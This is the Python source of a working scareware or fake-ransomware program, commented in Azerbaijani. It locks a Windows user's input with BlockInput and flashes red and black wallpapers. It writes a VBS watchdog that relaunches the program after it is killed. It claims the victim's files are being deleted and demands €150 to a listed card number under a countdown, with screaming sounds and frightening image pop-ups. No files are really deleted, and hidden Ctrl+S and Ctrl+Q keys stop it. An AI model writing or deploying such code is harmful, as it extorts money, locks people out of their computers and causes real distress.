import tkinter as tk
import tkinter.messagebox as mb
import threading
import time
import math
import ctypes
import random
import os
import sys
import subprocess

try:
    import winsound
except ImportError:
    winsound = None

BANK_ACCOUNT = "4169 7388 0772 6603"
CARD_NUMBER  = "4169 7388 0772 6603"
AMOUNT       = "€150.00"
START_TIME   = 10 * 60
PENALTY_TIME = 5 * 60
ERROR_EVERY  = 5

BG = "#000000"
RED = "#ff0000"
DARKRED = "#8b0000"
GLITCH = "#00ff99"

FACE_FILE = r"C:\Users\ibish\OneDrive\Desktop\fear.png"

# ---------- AVTO-YENİDƏN BAŞLAMA ----------
# Task Manager-dən öldürsələr, 3 saniyə sonra özü yenidən açılır.
AUTO_RESTART = True
RESTART_DELAY = 3

def relaunch_self():
    """Özünü yenidən başladır — proqram öldürüldükdən sonra."""
    time.sleep(RESTART_DELAY)
    try:
        if getattr(sys, "frozen", False):
            subprocess.Popen([sys.executable])
        else:
            subprocess.Popen([sys.executable, os.path.abspath(__file__)])
    except Exception:
        pass

def spawn_watcher():
    """Ayrıca kiçik köməkçi proses — əsas proses öləndə onu yenidən açır."""
    if not AUTO_RESTART:
        return
    try:
        bat = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                           "watchdog.vbs")
        script = (
            'Dim sh, fso, exePath\n'
            'Set sh = CreateObject("WScript.Shell")\n'
            'Set fso = CreateObject("Scripting.FileSystemObject")\n'
            'exePath = "' + (sys.executable if getattr(sys, "frozen", False)
                             else sys.executable) + '"\n'
            'Do\n'
            '  If fso.FileExists(exePath) Then\n'
            '    WScript.Sleep 3000\n'
            '    sh.Run "' + (
                sys.executable if getattr(sys, "frozen", False)
                else sys.executable + ' "' + os.path.abspath(__file__) + '"'
            ) + '", 0, False\n'
            '  End If\n'
            'Loop\n'
        )
        with open(bat, "w", encoding="utf-8") as f:
            f.write(script)
        subprocess.Popen(["wscript", bat],
                         creationflags=0x00000008 if os.name == "nt" else 0)
    except Exception:
        pass

# ---------- FON ŞƏKİLLƏRİ ----------
SPI_SETDESKWALLPAPER = 20
RED_BMP = r"C:\Users\Public\red_wallpaper.bmp"
BLACK_BMP = r"C:\Users\Public\black_wallpaper.bmp"

def make_wallpaper(path, r, g, b):
    try:
        with open(path, "wb") as f:
            w, h = 1920, 1080
            size = w * h * 3
            f.write(b"BM")
            f.write((54 + size).to_bytes(4, "little"))
            f.write((0).to_bytes(4, "little"))
            f.write((54).to_bytes(4, "little"))
            f.write((40).to_bytes(4, "little"))
            f.write(w.to_bytes(4, "little", signed=True))
            f.write(h.to_bytes(4, "little", signed=True))
            f.write((1).to_bytes(2, "little"))
            f.write((24).to_bytes(2, "little"))
            f.write((0).to_bytes(4, "little"))
            f.write(size.to_bytes(4, "little"))
            f.write((0).to_bytes(4, "little"))
            f.write((0).to_bytes(4, "little"))
            f.write((0).to_bytes(4, "little"))
            f.write((0).to_bytes(4, "little"))
            f.write(bytes([b, g, r]) * (w * h))
        return True
    except Exception:
        return False

def set_wallpaper(path):
    try:
        ctypes.windll.user32.SystemParametersInfoW(
            SPI_SETDESKWALLPAPER, 0, path, 3)
        return True
    except Exception:
        return False

old_wallpaper = None
try:
    buf = ctypes.create_unicode_buffer(260)
    ctypes.windll.user32.SystemParametersInfoW(0x0073, 260, buf, 0)
    old_wallpaper = buf.value
except Exception:
    old_wallpaper = None

make_wallpaper(RED_BMP, 255, 0, 0)
make_wallpaper(BLACK_BMP, 0, 0, 0)
set_wallpaper(RED_BMP)

root = tk.Tk()
root.title("System Scan")
root.geometry("640x420")
root.configure(bg=BG)
root.resizable(False, False)
root.attributes("-topmost", True)

time_left = START_TIME
index = 0
running = True
blink = False
drop_y = -40
drops = [40, 160, 290, 420, 540, 610]
wall_toggle = False
error_counter = 0

frame = tk.Frame(root, bg=RED, bd=0)
frame.place(x=8, y=8, width=624, height=404)

canvas = tk.Canvas(root, bg=BG, highlightthickness=0)
canvas.place(x=12, y=12, width=616, height=396)

shadow = canvas.create_oval(-300, -300, -100, -100, fill="#3a0000",
                            outline="", tags="shadow")

# ---------- KLAVİATURA BLOKU ----------
ALLOWED_KEYS = {"Control_L", "Control_R", "s", "S", "q", "Q"}

def key_block(event):
    if event.keysym in ALLOWED_KEYS:
        return
    return "break"

root.bind("<KeyPress>", key_block)

def win_key_block():
    try:
        ctypes.windll.user32.BlockInput(True)
        ctypes.windll.user32.mouse_event(0, 0, 0, 0, 0)
    except Exception:
        return
    while running:
        time.sleep(0.15)
    try:
        ctypes.windll.user32.BlockInput(False)
    except Exception:
        pass

# ---------- ASCII KƏLLƏ ----------
ASCII_SKULL = r"""
      ______
    .-'      '-.
   /          \
  |   O    O   |
  |     __     |
   \   /  \   /
    '-.____.-'
"""

skull_art = tk.Label(root, text=ASCII_SKULL, font=("Consolas", 10, "bold"),
                     fg=RED, bg=BG, justify="center")
skull_art.place(x=430, y=150)

def skull_cycle():
    if not running:
        return
    skull_art.config(fg=random.choice([RED, "#ffffff", "#660000", GLITCH]))
    root.after(random.randint(300, 900), skull_cycle)

# ---------- FON DƏYİŞMƏSİ ----------
def wallpaper_cycle():
    global wall_toggle
    while running:
        time.sleep(random.uniform(2.0, 3.0))
        if not running:
            break
        wall_toggle = not wall_toggle
        set_wallpaper(RED_BMP if wall_toggle else BLACK_BMP)

# ---------- QORXULU ÜZ ----------
face_window = None

def show_face():
    global face_window
    if not running or not os.path.exists(FACE_FILE):
        return
    try:
        sw = root.winfo_screenwidth()
        sh = root.winfo_screenheight()
        size = random.randint(260, 480)
        x = random.randint(0, max(0, sw - size))
        y = random.randint(0, max(0, sh - size))

        win = tk.Toplevel(root)
        win.overrideredirect(True)
        win.geometry("%dx%d+%d+%d" % (size, size, x, y))
        win.configure(bg="black")
        win.attributes("-topmost", True)
        try:
            img = tk.PhotoImage(file=FACE_FILE)
            factor = max(1, img.width() // size + 1)
            img = img.subsample(factor, factor)
            lbl = tk.Label(win, image=img, bg="black", bd=0)
            lbl.image = img
            lbl.pack(fill="both", expand=True)
        except Exception:
            lbl = tk.Label(win, text="☠", font=("Impact", 90),
                           fg="#ffffff", bg="black")
            lbl.pack(fill="both", expand=True)

        face_window = win
        win.after(random.randint(2000, 3000), lambda w=win: destroy_face(w))
    except Exception:
        pass

def destroy_face(win):
    try:
        win.destroy()
    except Exception:
        pass

def face_loop():
    while running:
        time.sleep(0.4)
        if not running:
            break
        show_face()
        time.sleep(random.uniform(2.2, 3.2))

# ---------- QALAN EFFEKTLƏR ----------
def shadow_move():
    if not running:
        return
    x = random.randint(60, 460)
    y = random.randint(40, 300)
    r = random.randint(70, 150)
    canvas.coords(shadow, x, y, x + r * 1.4, y + r)
    canvas.itemconfig(shadow, fill="#3a0000" if random.random() < 0.45 else BG)
    root.after(380, shadow_move)

def draw_drops():
    global drop_y
    if not running:
        return
    canvas.delete("drop")
    for i, x in enumerate(drops):
        y = (drop_y + i * 55) % 420 - 40
        canvas.create_oval(x, y, x + 6, y + 16, fill=DARKRED,
                           outline="", tags="drop")
    drop_y += 4
    root.after(80, draw_drops)

flash = tk.Frame(root, bg=RED, bd=0)

def glitch_flash():
    if not running:
        return
    if random.random() < 0.25:
        flash.place(x=0, y=0, width=640, height=420)
        root.after(random.randint(40, 110),
                   lambda: flash.place_forget() if running else None)
    root.after(220, glitch_flash)

def glitch_text():
    if not running:
        return
    words = ["YOUR FILES ARE SCANNING AND DELETING",
             "Y0UR F1LES ARE SC4NN1NG AND DELET1NG",
             "HƏR ŞEY OĞURLANIR... KOMPUTER SIFIRLANIR... SİLİNİR...",
             "SİSTEM ÇÖKÜR  ERROR 0x0000DEAD",
             "░▒▓█ FAYLLAR SİLİNİR █▓▒░"]
    title.config(text=random.choice(words),
                 fg=random.choice([RED, "#ff5555", "#aa0000", "#ffffff"]))
    root.after(random.randint(250, 700), glitch_text)

def glitch_shake():
    if not running:
        return
    x = root.winfo_x() + random.randint(-6, 6)
    y = root.winfo_y() + random.randint(-6, 6)
    root.geometry("+%d+%d" % (x, y))
    root.after(60, glitch_shake)

def glitch_symbols():
    if not running:
        return
    syms = ["☠", "☣", "█", "▓", "▒", "░", "†", "☩", "✖"]
    s = random.choice(syms)
    x = random.randint(20, 560)
    y = random.randint(110, 360)
    item = canvas.create_text(x, y, text=s,
                              fill=random.choice([RED, "#aa0000", GLITCH]),
                              font=("Consolas", random.randint(14, 34), "bold"),
                              tags="sym")
    root.after(500, lambda: canvas.delete(item) if running else None)
    root.after(random.randint(180, 420), glitch_symbols)

skull = tk.Label(root, text="☠  ☣  ☠", font=("Segoe UI Symbol", 30, "bold"),
                 fg=RED, bg=BG)
skull.place(x=250, y=18)

title = tk.Label(root, text="YOUR FILES ARE SCANNING AND DELETING",
                 font=("Impact", 17), fg=RED, bg=BG)
title.place(x=95, y=78)

scan_label = tk.Label(root, text="", font=("Consolas", 10),
                      fg="#cccccc", bg=BG, justify="left")
scan_label.place(x=40, y=120)

pay = tk.Label(root, text="To prevent this action, pay now:",
               font=("Segoe UI", 11, "bold"), fg="#ffffff", bg=BG)
pay.place(x=190, y=200)

bank = tk.Label(root, text="Bank account: " + BANK_ACCOUNT + "\n"
                           "Card: " + CARD_NUMBER + "\n"
                           "Amount: " + AMOUNT,
                font=("Segoe UI", 11), fg="#7dff7d", bg=BG, justify="left")
bank.place(x=200, y=226)

count = tk.Label(root, text="", font=("Consolas", 24, "bold"),
                 fg=RED, bg=BG)
count.place(x=200, y=318)

err_label = tk.Label(root, text="ERROR: 0x0000DEAD", font=("Consolas", 10, "bold"),
                     fg=GLITCH, bg=BG)
err_label.place(x=20, y=378)

def error_counter_loop():
    global error_counter
    while running:
        time.sleep(ERROR_EVERY)
        if not running:
            break
        error_counter += 1
        root.after(0, update_error_label)

def update_error_label():
    if running:
        err_label.config(text="ERROR: 0x%08X  (%d)" % (
            0xDFAD + error_counter * 0x1111, error_counter),
            fg=random.choice([GLITCH, RED, "#ffffff"]))

fake_files = [
    r"C:\Users\Admin\Documents\taxes_2025.pdf",
    r"C:\Users\Admin\Pictures\holiday_01.jpg",
    r"C:\Users\Admin\Desktop\project.docx",
    r"C:\Windows\System32\config\SYSTEM",
    r"C:\Users\Admin\Videos\birthday.mp4",
    r"C:\Users\Admin\Documents\passwords.txt",
    r"C:\Program Files\Common\data\data0001.dat",
    r"C:\Users\Admin\Music\song.mp3",
]

# ---------- SƏSLƏR ----------
sound_on = True

def tone(freq, ms):
    if winsound is None or not sound_on:
        return
    try:
        winsound.Beep(int(freq), int(ms))
    except Exception:
        pass

def scream():
    """Qəfil qışqırıq — xəta pəncərəsi açılanda."""
    if winsound is None or not sound_on:
        return
    try:
        for f in (1200, 1800, 1500, 2100, 1700):
            if not sound_on:
                return
            winsound.Beep(f, 60)
    except Exception:
        pass

def creepy_sound():
    base = 90.0
    while running and sound_on:
        for step in range(24):
            if not running or not sound_on:
                break
            tone(base + step * 12 + int(25 * math.sin(step * 0.7)), 180)
            time.sleep(0.05)
        time.sleep(1.0)
        for step in range(24):
            if not running or not sound_on:
                break
            tone(360 - step * 12, 160)
            time.sleep(0.05)
        time.sleep(0.8)

def heartbeat():
    """Ürək döyüntüsü — vaxt azaldıqca sürətlənir."""
    base_interval = 1.4
    while running and sound_on:
        if time_left <= 120:
            interval = base_interval * 0.5
            tone(70, 90)
            time.sleep(0.12)
            tone(60, 110)
        else:
            interval = base_interval
            tone(55, 120)
            time.sleep(0.18)
            tone(45, 150)
        time.sleep(interval)

def squirm_sound():
    while running and sound_on:
        for _ in range(12):
            if not running or not sound_on:
                break
            tone(1400 + int(900 * abs(math.sin(time.time() * 5))), 40)
            time.sleep(0.06)
        if not running or not sound_on:
            break
        tone(320, 120)
        time.sleep(0.35)
        time.sleep(1.2)

def glitch_sound():
    while running and sound_on:
        time.sleep(random.uniform(0.6, 1.8))
        if not running or not sound_on:
            break
        for _ in range(random.randint(2, 5)):
            tone(random.randint(900, 2600), random.randint(20, 50))
            time.sleep(0.02)

def error_popups():
    next_time = time.time() + ERROR_EVERY
    while running:
        if time.time() >= next_time:
            if running:
                f = random.choice(fake_files)
                root.after(0, lambda ff=f: popup_error(ff))
                threading.Thread(target=scream, daemon=True).start()
            next_time += ERROR_EVERY
        time.sleep(0.1)

def popup_error(filename):
    if not running:
        return
    try:
        mb.showwarning("Windows Error",
                       "File Deleted\n\n" + filename + "\n\n"
                       "Your file has been deleted permanently.\n"
                       "Error code: 0x0000DEAD",
                       parent=root)
    except Exception:
        pass

def redraw():
    m = time_left // 60
    s = time_left % 60
    count.config(text="QALAN VAXT: %02d:%02d" % (m, s))
def tick():
    global time_left
    if not running:
        return
    if time_left > 0:
        time_left -= 1
        redraw()
        root.after(1000, tick)
    else:
        redraw()
        scan_label.config(text="Deletion in progress...")

def scan():
    global index
    if not running:
        return
    index = (index + 1) % len(fake_files)
    lines = []
    for i in range(3):
        lines.append("  deleting  " + fake_files[(index - i) % len(fake_files)])
    scan_label.config(text="Scanning:\n" + "\n".join(lines))
    root.after(700, scan)

def pulsing():
    global blink
    if not running:
        return
    blink = not blink
    skull.config(fg=RED if blink else "#660000")
    count.config(fg=RED if blink else "#ffaa00")
    root.after(450, pulsing)

def stop_everything(event=None):
    global running, sound_on
    running = False
    sound_on = False
    try:
        ctypes.windll.user32.BlockInput(False)
    except Exception:
        pass
    if winsound is not None:
        try:
            winsound.PlaySound(None, winsound.SND_PURGE)
        except Exception:
            pass
    scan_label.config(text="Scan paused. Files saved.")

def close_attempt():
    global time_left
    mb.showwarning("Warning",
                   "YOU CANNOT CLOSE IT! IF YOU TRY TO CLOSE IT AGAIN "
                   "THE COUNTDOWN WILL BE 5 MINUTES!")
    if time_left > PENALTY_TIME:
        time_left = PENALTY_TIME
    redraw()
    return "break"

def real_close(event=None):
    global running, sound_on
    if not running:
        running = False
        sound_on = False
        try:
            ctypes.windll.user32.BlockInput(False)
        except Exception:
            pass
        if old_wallpaper:
            set_wallpaper(old_wallpaper)
        # Task Manager agenti əvvəl bağla
        try:
            subprocess.call(["taskkill", "/f", "/im", "wscript.exe"])
        except Exception:
            pass
        root.destroy()

root.protocol("WM_DELETE_WINDOW", close_attempt)
root.bind("<Alt-F4>", lambda e: close_attempt())
root.bind_class("Tk", "<Alt-F4>", lambda e: close_attempt())
root.bind("<Control-s>", stop_everything)
root.bind("<Control-S>", stop_everything)
root.bind("<Control-q>", real_close)
root.bind("<Control-Q>", real_close)

spawn_watcher()

redraw()
tick()
scan()
pulsing()
shadow_move()
draw_drops()
glitch_flash()
glitch_text()
glitch_shake()
glitch_symbols()
skull_cycle()

threading.Thread(target=wallpaper_cycle, daemon=True).start()
threading.Thread(target=face_loop, daemon=True).start()
threading.Thread(target=creepy_sound, daemon=True).start()
threading.Thread(target=heartbeat, daemon=True).start()
threading.Thread(target=squirm_sound, daemon=True).start()
threading.Thread(target=glitch_sound, daemon=True).start()
threading.Thread(target=error_popups, daemon=True).start()
threading.Thread(target=error_counter_loop, daemon=True).start()
threading.Thread(target=win_key_block, daemon=True).start()

root.mainloop()